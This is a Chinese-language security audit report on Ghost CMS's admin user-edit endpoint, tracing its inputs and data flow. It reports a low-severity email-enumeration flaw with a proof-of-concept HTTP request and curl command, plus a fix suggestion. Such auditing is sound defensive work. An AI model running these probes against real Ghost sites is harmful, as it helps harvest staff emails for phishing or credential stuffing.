# 接口审计报告

## 1. 审计入口
- 审计函数：`api.users.edit`
- 路由/URL：`PUT /ghost/api/admin/users/:id`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js#L102)
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 路径参数 | `id` | `req.params.id` | string | 是 | 用户主键 |
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | integration token 会被拒绝写入 |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| Body | `users[0].email` | JSON Body | string/email | 是 | 更新邮箱 |
| Body | `users[0].roles` | JSON Body | array | 是 | 属于 unsafeAttrs |
| Body | 其他公开资料字段 | JSON Body | string/bool | 是 | name/slug/bio/images 等 |
| 查询参数 | `include` | `req.query.include` | string | 是 | 允许角色/权限相关 include |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js#L102) 注册为 `PUT /ghost/api/admin/users/:id`。
2. `tokenPermissionCheck` 不允许 integration token 对 `users` 发起 `PUT`，因此写操作不向 integration token 开放。
3. 控制器 [users.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/users.js#L134) 把 `status/roles` 作为 `unsafeAttrs` 交给权限系统。
4. `User.edit()` 会先检测邮箱重复：
   - `self.getByEmail(data.email, options)`
   - 若存在且不是当前用户，返回 `Email is already in use`
   见 [user.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/models/user.js#L540)。
5. 若传入 `roles`，模型会进一步解析角色并进入 `User.permissible()` 进行复杂角色边界校验，见 [user.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/models/user.js#L823)。
6. 若修改的是公开资料字段，控制器会设置 `X-Cache-Invalidate: /*`，见 [users.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/users.js#L158)。

## 4. 漏洞列表

### 漏洞 1: 邮箱重复检查形成后台邮箱枚举
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  当调用者尝试把某个用户的邮箱改成已存在邮箱时，接口会明确返回 `Email is already in use`。这给有权限的后台用户提供了一个可脚本化的邮箱存在性探针。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/users/:id`
  -> `api.users.edit`
  -> `User.edit`
  -> `self.getByEmail(data.email, options)`
  -> 若存在则 `ValidationError("Email is already in use")`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/users/6645f31c9c8d3a0012345678 HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=<valid-session>
Content-Type: application/json

{
  "users": [
    {
      "email": "target-admin@example.com"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -X PUT \
  -H 'Cookie: ghost-admin-api-session=<valid-session>' \
  -H 'Content-Type: application/json' \
  --data '{"users":[{"email":"target-admin@example.com"}]}' \
  'https://target/ghost/api/admin/users/6645f31c9c8d3a0012345678'
```
- 影响：
  可确认后台用户邮箱是否存在，辅助钓鱼或撞库。
- 利用前提：
  需要具备用户编辑权限。
- 现有防护：
  后台鉴权；角色边界校验。
- 修复建议：
  对外返回更通用的错误，不区分邮箱已存在和其他校验失败。

## 5. 待验证点
- 需要确认哪些 staff 角色具备编辑其他用户资料的能力。

## 6. 结论
这个接口没有向 integration token 开放写能力，主要风险在于后台邮箱枚举和高影响用户资料修改面。
